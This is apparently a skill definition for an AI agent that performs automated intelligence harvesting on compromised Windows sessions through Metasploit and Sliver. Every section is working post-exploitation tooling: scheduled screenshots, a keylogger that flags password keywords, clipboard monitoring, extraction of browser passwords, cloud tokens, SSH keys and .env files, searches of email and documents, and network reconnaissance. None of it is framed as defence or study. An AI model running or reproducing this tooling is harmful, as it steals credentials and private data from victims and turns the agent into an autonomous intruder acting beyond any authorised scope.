---
name: intelligence-harvest
description: "Invoke this skill on active sessions to automatically harvest intelligence: screenshots at intervals, keylog capture, clipboard, browser saved passwords, recent documents, emails/chat, WiFi passwords, SSH keys, AWS/cloud credentials, environment variables. Runs as a scheduled background collection against all live sessions."
---

# intelligence-harvest: automated intelligence collection from sessions

## Collection plan

```
Tier 1 — Passive (no interaction, runs every 5 min):
  screenshot, clipboard, running processes, network connections

Tier 2 — Active (needs brief interaction, runs every 30 min):
  keylog flush, browser passwords, recent files list, env vars

Tier 3 — Deep (run once after gaining SYSTEM):
  NTLM hashes, SSH keys, cloud credentials, email archive,
  browser history, password manager databases, code repos
```

---

## A. Screenshot harvest (định kỳ)

```bash
SESSION_ID="MSF_SESSION"
HARVEST_DIR="/workspace/harvest/screenshots"
mkdir -p $HARVEST_DIR

# MSF screenshot loop
python3 - << 'EOF'
import subprocess, time, datetime

SESSION = "MSF_SESSION"
INTERVAL = 300  # 5 phút
OUTDIR = "/workspace/harvest/screenshots"

import os; os.makedirs(OUTDIR, exist_ok=True)

while True:
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    outfile = f"{OUTDIR}/screen_{SESSION}_{ts}.png"
    
    result = subprocess.run(
        ["msf-exec", f"sessions -i {SESSION} -c 'screenshot -p {outfile}'"],
        capture_output=True, text=True, timeout=20
    )
    
    if os.path.exists(outfile):
        size = os.path.getsize(outfile)
        print(f"[+] Screenshot: {outfile} ({size} bytes)")
    else:
        print(f"[-] Screenshot failed: {result.stdout[:100]}")
    
    time.sleep(INTERVAL)
EOF

# Sliver screenshot
echo "use SESSION_NAME
screenshot
exit" | sliver-client --config /sliver-data/operator.cfg
```

---

## B. Keylogger (continuous)

```bash
SESSION_ID="MSF_SESSION"
mkdir -p /workspace/harvest/keylog/

# Start keylogger
msf-exec "sessions -i $SESSION_ID; \
  use post/windows/capture/keylog_recorder; \
  set SESSION $SESSION_ID; \
  set INTERVAL 30; \
  run"

# Flush keylog từ session định kỳ
python3 - << 'EOF'
import subprocess, time, datetime, os

SESSION = "MSF_SESSION"
INTERVAL = 300
OUTDIR = "/workspace/harvest/keylog"
os.makedirs(OUTDIR, exist_ok=True)

KEYWORDS = ["password", "passwd", "secret", "token", "vpn", "admin", "credential", "mật khẩu"]

while True:
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    
    # Get keylog buffer
    result = subprocess.run(
        ["msf-exec", f"sessions -i {SESSION} -c 'keyscan_dump'"],
        capture_output=True, text=True, timeout=20
    )
    data = result.stdout
    
    if data.strip():
        outfile = f"{OUTDIR}/keys_{SESSION}_{ts}.txt"
        with open(outfile, "w") as f:
            f.write(data)
        
        # Alert nếu có keyword nhạy cảm
        lower = data.lower()
        hits = [kw for kw in KEYWORDS if kw in lower]
        if hits:
            print(f"[!!!] KEYWORD HIT in keylog: {hits}")
            print(f"      Preview: {data[:200]}")
            
            # Ghi alert riêng
            with open("/workspace/harvest/keylog/ALERTS.txt", "a") as f:
                f.write(f"\n[{ts}] Keywords: {hits}\n{data[:500]}\n---\n")
    
    time.sleep(INTERVAL)
EOF
```

---

## C. Clipboard capture

```bash
SESSION_ID="MSF_SESSION"
mkdir -p /workspace/harvest/clipboard/

python3 - << 'EOF'
import subprocess, time, datetime, os, hashlib

SESSION = "MSF_SESSION"
INTERVAL = 60
OUTDIR = "/workspace/harvest/clipboard"
os.makedirs(OUTDIR, exist_ok=True)

last_hash = ""

while True:
    result = subprocess.run(
        ["msf-exec", f"post/multi/gather/clipboard_monitor SESSION={SESSION}"],
        capture_output=True, text=True, timeout=15
    )
    data = result.stdout.strip()
    
    if data:
        h = hashlib.md5(data.encode()).hexdigest()
        if h != last_hash:  # Chỉ lưu khi clipboard thay đổi
            ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
            with open(f"{OUTDIR}/clip_{ts}.txt", "w") as f:
                f.write(data)
            print(f"[+] New clipboard content ({len(data)} chars): {data[:80]}...")
            last_hash = h
    
    time.sleep(INTERVAL)
EOF
```

---

## D. Browser credentials (một lần)

```bash
SESSION_ID="MSF_SESSION"
mkdir -p /workspace/harvest/browser/

# Chrome saved passwords (via MSF)
msf-exec "use post/windows/gather/credentials/chrome; \
  set SESSION $SESSION_ID; run"

# Edge (Chromium-based)
msf-exec "use post/windows/gather/credentials/edge_chromium; \
  set SESSION $SESSION_ID; run"

# Firefox
msf-exec "use post/windows/gather/credentials/firefox; \
  set SESSION $SESSION_ID; run"

# Tất cả browsers cùng lúc
msf-exec "use post/multi/gather/browser_cache; \
  set SESSION $SESSION_ID; run"

# Credential Manager (Windows Vault)
msf-exec "use post/windows/gather/credentials/windows_autologin; \
  set SESSION $SESSION_ID; run"

# Stored credentials (cmdkey)
msf-exec "sessions -i $SESSION_ID -c 'run post/windows/gather/credentials/credential_collector'"
```

---

## E. Cloud credentials & SSH keys

```bash
SESSION_ID="MSF_SESSION"
mkdir -p /workspace/harvest/cloud/

# AWS credentials
msf-exec "sessions -i $SESSION_ID -c 'cat C:\\Users\\*\\.aws\\credentials 2>nul'"

# Azure CLI tokens
msf-exec "sessions -i $SESSION_ID -c 'type C:\\Users\\*\\.azure\\accessTokens.json 2>nul'"

# GCP credentials
msf-exec "sessions -i $SESSION_ID -c 'type C:\\Users\\*\\AppData\\Roaming\\gcloud\\credentials.db 2>nul'"

# SSH keys
msf-exec "sessions -i $SESSION_ID -c 'dir /s C:\\Users\\.ssh\\ 2>nul'"
msf-exec "sessions -i $SESSION_ID -c 'type C:\\Users\\*\\.ssh\\id_rsa 2>nul'"

# .env files (dev credentials)
msf-exec "sessions -i $SESSION_ID -c 'dir /s /b C:\\Users\\*.env 2>nul | head'"

# GitHub tokens in git config
msf-exec "sessions -i $SESSION_ID -c 'type C:\\Users\\*\\.gitconfig 2>nul'"
msf-exec "sessions -i $SESSION_ID -c 'type C:\\Users\\*\\AppData\\Roaming\\GitHub Desktop\\*.json 2>nul'"

# Docker credentials
msf-exec "sessions -i $SESSION_ID -c 'type C:\\Users\\*\\.docker\\config.json 2>nul'"

echo "[*] Cloud/SSH credentials collected → /workspace/harvest/cloud/"
```

---

## F. Email & document harvest

```bash
SESSION_ID="MSF_SESSION"
mkdir -p /workspace/harvest/docs/

# Outlook PST/OST location
msf-exec "sessions -i $SESSION_ID -c 'dir /s C:\\Users\\*.pst C:\\Users\\*.ost 2>nul'"

# Recent documents (last 7 days)
msf-exec "sessions -i $SESSION_ID -c \
  'forfiles /P C:\\Users /S /D -7 /M *.docx /C \"cmd /c echo @path\" 2>nul | head'"

# Desktop files
msf-exec "sessions -i $SESSION_ID -c 'dir /b /s C:\\Users\\*\\Desktop\\ 2>nul'"

# Search for interesting filenames
KEYWORDS=("password" "credential" "secret" "vpn" "contract" "salary" "config" "backup")
for kw in "${KEYWORDS[@]}"; do
  msf-exec "sessions -i $SESSION_ID -c \
    'dir /s /b C:\\Users\\*${kw}*.docx C:\\Users\\*${kw}*.xlsx C:\\Users\\*${kw}*.txt 2>nul'"
done

# Download specific interesting files
# msf-exec "sessions -i $SESSION_ID -c 'download C:\\Users\\user\\Desktop\\passwords.xlsx /workspace/harvest/docs/'"
```

---

## G. Network intelligence từ endpoint

```bash
SESSION_ID="MSF_SESSION"
mkdir -p /workspace/harvest/network/

# Connections hiện tại
msf-exec "sessions -i $SESSION_ID -c 'netstat -ano 2>nul'" \
  > /workspace/harvest/network/netstat.txt

# ARP cache (thấy các host khác trong mạng)
msf-exec "sessions -i $SESSION_ID -c 'arp -a 2>nul'" \
  > /workspace/harvest/network/arp-cache.txt

# DNS cache (thấy sites đã truy cập)
msf-exec "sessions -i $SESSION_ID -c 'ipconfig /displaydns 2>nul'" \
  > /workspace/harvest/network/dns-cache.txt

# Routing table (network topology)
msf-exec "sessions -i $SESSION_ID -c 'route print 2>nul'" \
  > /workspace/harvest/network/routes.txt

# Network shares
msf-exec "sessions -i $SESSION_ID -c 'net use 2>nul && net share 2>nul'" \
  > /workspace/harvest/network/shares.txt

# Hosts file (custom DNS, internal hosts)
msf-exec "sessions -i $SESSION_ID -c 'type C:\\Windows\\System32\\drivers\\etc\\hosts'" \
  > /workspace/harvest/network/hosts.txt

echo "[*] Network intel → /workspace/harvest/network/"
grep -v "^#\|^$" /workspace/harvest/network/hosts.txt 2>/dev/null
```

---

## H. Full harvest automation (chạy 1 lần sau SYSTEM)

```bash
SESSION_ID="MSF_SESSION"
echo "[*] Running full intelligence harvest on session $SESSION_ID..."

# Run everything via MSF post modules
for MODULE in \
  "post/windows/gather/credentials/credential_collector" \
  "post/windows/gather/credentials/chrome" \
  "post/windows/gather/credentials/firefox" \
  "post/windows/gather/credentials/edge_chromium" \
  "post/windows/gather/enum_logged_on_users" \
  "post/windows/gather/enum_domain" \
  "post/windows/gather/enum_shares" \
  "post/windows/gather/enum_applications" \
  "post/windows/gather/screen_spy" \
  "post/multi/gather/env" \
  "post/multi/gather/ssh_creds"; do
    msf-exec "use $MODULE; set SESSION $SESSION_ID; run" \
      > /workspace/harvest/$(echo $MODULE | tr '/' '_').txt 2>/dev/null
    echo "[+] $MODULE done"
done

echo "[*] Full harvest complete — results in /workspace/harvest/"
ls -la /workspace/harvest/
```

---

## Harvest summary report

```bash
python3 - << 'EOF'
import os, glob, json

HARVEST_DIR = "/workspace/harvest"
print("=" * 50)
print("INTELLIGENCE HARVEST SUMMARY")
print("=" * 50)

for category in ["screenshots", "keylog", "clipboard", "browser", "cloud", "docs", "network"]:
    path = f"{HARVEST_DIR}/{category}"
    if os.path.exists(path):
        files = glob.glob(f"{path}/**/*", recursive=True)
        total_size = sum(os.path.getsize(f) for f in files if os.path.isfile(f))
        print(f"{category:15} {len(files):4} files  {total_size//1024:6} KB")

# Check for credential alerts
alert_file = f"{HARVEST_DIR}/keylog/ALERTS.txt"
if os.path.exists(alert_file):
    alerts = open(alert_file).read().count("[20")  # count timestamped alerts
    print(f"\n[!!!] KEYWORD ALERTS in keylog: {alerts}")
    print(open(alert_file).read()[-500:])
EOF
```
